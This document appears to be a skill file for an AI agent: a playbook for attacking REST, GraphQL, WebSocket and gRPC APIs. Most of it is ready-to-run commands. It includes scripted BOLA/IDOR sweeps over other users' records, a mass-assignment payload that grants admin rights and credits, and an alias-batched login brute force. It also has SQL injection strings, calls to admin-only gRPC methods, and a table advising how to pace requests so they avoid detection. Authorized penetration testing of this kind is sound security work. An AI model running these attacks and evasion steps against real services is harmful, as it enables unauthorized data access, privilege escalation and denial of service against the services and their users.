---
name: s3x-api-graphql-abuse
description: API and GraphQL assault — BOLA/BFLA, mass assignment, excessive data exposure, introspection and query-cost abuse, alias batching, WebSocket and gRPC testing, mobile-backend parity gaps. Use on REST, GraphQL, gRPC or WebSocket surfaces of an authorized target. Skip server-rendered form apps, which belong to s3x-web-app-assault.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [api, graphql, bola, bfla, mass-assignment, websocket, grpc, owasp-api]
---

# 🔌 API, GraphQL & gRPC Abuse

> APIs hand you the object model for free. The bug is almost never the parser —
> it is the missing `WHERE tenant_id = ?`.

## When to use

- Recon found `/api`, `/graphql`, `/v1|v2`, mobile app traffic, or a WebSocket.
- A SPA's JS bundle calls endpoints the UI never renders.

## Preconditions

- Proxy capture of a real client session (web or mobile) at two privilege levels.
- Endpoint inventory from bundles/descriptors, not from guessing.
- Schema or OpenAPI docs where available.
- Rate budget so the BOLA sweep does not trip the limiter.

## Phase 0 — Inventory (do not skip)

```bash
# from the recon bundle dump
grep -ohE '"/?(api|v[0-9]|graphql|rest|rpc)[^"]*"' js/*.js | tr -d '"' | sort -u
# OpenAPI / gRPC descriptors
for p in /openapi.json /swagger.json /v3/api-docs /api-docs /swagger-ui.html; do
  curl -s -o /dev/null -w "$p %{http_code}\n" "https://$T$p"; done
# HTTP method surface on a known route
for m in GET POST PUT PATCH DELETE OPTIONS HEAD TRACE; do
  curl -s -o /dev/null -w "$m %{http_code} " -X $m "https://$T/api/users"; done; echo
```

Check `OPTIONS` for `Allow`, and diff the mobile app's API version against web —
parity gaps are where auth checks are missing.

## BOLA / IDOR at API scale

Automate the *comparison*, not the guessing:

```bash
# 1. harvest IDs from a list endpoint as user A
curl -s -b a.jar "https://$T/api/orders?limit=200" | jq -r '.items[].id' > ids.txt
# 2. replay each as user B, keep bodies of 200s
while read -r id; do
  curl -s -b b.jar -o "resp_$id.json" -w "%{http_code} $id\n" "https://$T/api/orders/$id"
done < ids.txt | awk '$1==200'
# 3. prove ownership mismatch
jq -r '.user_id' resp_*.json | sort | uniq -c
```

Nested resources matter more than top level: `/api/orgs/{org}/members/{uid}/role`,
`/api/projects/{p}/files/{f}`. Test **every verb**, and test the bulk/batch
endpoints (`POST /api/orders/batch` with foreign IDs inside).

Also test the flattening trick: some frameworks accept `/api/me/orders/123` for
another user's order if the route matcher is loose, and `?id=` override on top of
a path ID (`/api/orders/123?id=456`).

## BFLA / function-level

- Verb swap on a privileged route (`GET /admin/users` 403 → `POST` may pass).
- Role parameter: `?role=admin`, `{"role":"admin"}` in update payloads.
- Internal routes discovered in an admin bundle, called with a user token.
- `/internal/`, `/debug/`, `/actuator/`, `/metrics`, `/.well-known/` exposure.

## Mass assignment

Send the **full object** from a GET back as PUT/PATCH plus extra fields:

```bash
curl -s -b a.jar "https://$T/api/users/me" | jq . > me.json
jq '.role="admin" | .email_verified=true | .credits=99999 | .org_id="<other org>"' me.json > evil.json
curl -s -b a.jar -X PATCH "https://$T/api/users/me" -H 'content-type: application/json' -d @evil.json
```

Field names to always try: `role`, `roles[]`, `is_admin`, `is_staff`, `verified`,
`email_verified`, `plan`, `tier`, `credits`, `balance`, `org_id`, `tenant_id`,
`owner_id`, `permissions`, `scopes`, `created_at`, `deleted_at`,
`features{...}`. On Java/Spring targets also try nested `_links`, `id` override,
and `class`/`type` keys (Jackson polymorphic).

## Excessive data exposure

Compare what the API returns to what the UI shows. Serializers leak
`password_hash`, `mfa_secret`, `internal_notes`, `ssn`, `stripe_customer_id`,
`api_key`, soft-deleted rows, other tenants' nested objects. Then check for
`?expand=`, `?include=`, `?fields=all`, `?depth=3` — expansion endpoints often
skip field filtering entirely.

## GraphQL

### Introspection and schema

```bash
curl -s "https://$T/graphql" -H 'content-type: application/json' \
  -d '{"query":"{__schema{types{name fields{name type{name kind ofType{name}}}}}}"}' | jq . > schema.json
# get a named query for tooling
python3 -c "import json;s=json.load(open('schema.json'));print('\n'.join(t['name'] for t in s['data']['__schema']['types'] if not t['name'].startswith('__')))"
```

Introspection disabled? Field-suggestion errors (`"Did you mean ..."`), GraphiQL
at `/graphiql`, `/playground`, `__type(name:"User")` still work.

### Auth flaws specific to GraphQL

- Multiple operations in one request: the gateway checks auth on the first,
  resolver-level checks are missing on the second.
- Aliases to brute-force/minify — 100 attempts in one HTTP request:

```graphql
mutation {
  a:login(user:"admin",pass:"a"){token}
  b:login(user:"admin",pass:"b"){token}
}
```

- Deep nesting for cost abuse / DoS (`{a{f{b{c{...}}}}}` 15 deep), recursive
  fragments, `@defer`/`@stream` amplification.
- `__typename`-driven type confusion, node lookups (`node(id:"...")`) as a universal
  IDOR: base64 of `Type:123` is trivial to forge.
- Introspection of *mutations* reveals admin-only writes — call them with a user token.

### GraphQL injection sinks

String interpolation in resolvers carries over: SQLi/NoSQLi in filter args
(`filter:{name:"' OR 1=1-- -"}`), SSRF in URL args, path traversal in `upload`.
Then SQL injection through `orderBy` enums is a classic.

## WebSocket

```bash
# handshake and message capture
websocat -H 'Cookie: session=x' wss://$T/ws
```

Test: auth on connect vs per-message (send a message with another user's
`room_id`), origin check (connect with `Origin: https://evil`), message-level
IDOR, `JSON.parse` of `e.data` into a render sink (→ XSS per
`s3x-client-side-exploitation`), and connection flooding for cost.

## gRPC

```bash
grpcurl -plaintext $T:443 list
grpcurl -plaintext -d '{"id":"1"}' $T:443 pkg.User/Get
# reflection off? feed the proto from the mobile APK/server descriptor
grpcurl -import-path ./proto -proto svc.proto -d @ $T:443 pkg.Admin/CreateUser < in.json
```

gRPC traffic is rarely authenticated per-method and almost never WAF'd. Test
with a user-level bearer token on admin-only service methods; check for
`grpc-web` endpoints (browser-exposed, JSON-ish, easier).

## Rate-limit and cost abuse

Establish whether counters are per-IP, per-token, per-endpoint. Then find an
expensive endpoint (search with wildcard, report export, PDF render, email send)
and quantify cost per call for the report.

## Telemetry map

| Action | Artifact | Blending |
|--------|----------|----------|
| Introspection | one POST, sometimes blocked | single request, normal UA |
| Alias batching | 1 request, N logins | looks like a page load |
| BOLA sweep | N 200s, sequential IDs | 5 rps, spread over minutes |
| Mass assignment | PATCH with extra fields | one request per field group |
| gRPC | HTTP/2 stream, no WAF | naturally quiet |

## Failure modes

- **Everything 401/403 with a fresh token** — token scope too small; re-auth and
  check the `scope` claim, or move to the mobile flow.
- **GraphQL returns `200` with `errors`** — expected; read the error, it is a
  schema oracle.
- **BOLA sweep returns your own data** — you reused user A's cookie for B's pass
  through a shared jar. Keep separate jars.
- **`/graphql` 405** — it is a different path per deployment; take it from the
  bundle, not from guessing.

## Checklist

- [ ] Endpoint inventory from bundles/descriptors, not brute force
- [ ] Method surface enumerated per route
- [ ] BOLA tested per verb, per nesting level, per batch endpoint
- [ ] Mass assignment field list pushed on every writable object
- [ ] GraphQL schema extracted and mutations reviewed
- [ ] WebSocket per-message auth verified
- [ ] gRPC reflection or descriptor-driven enumeration done
- [ ] One request/response pair retained per finding

## Handoff

→ `s3x-auth-token-bypass`, `s3x-injection-mastery`, `s3x-covert-exfil`,
`s3x-report-deliverable`.
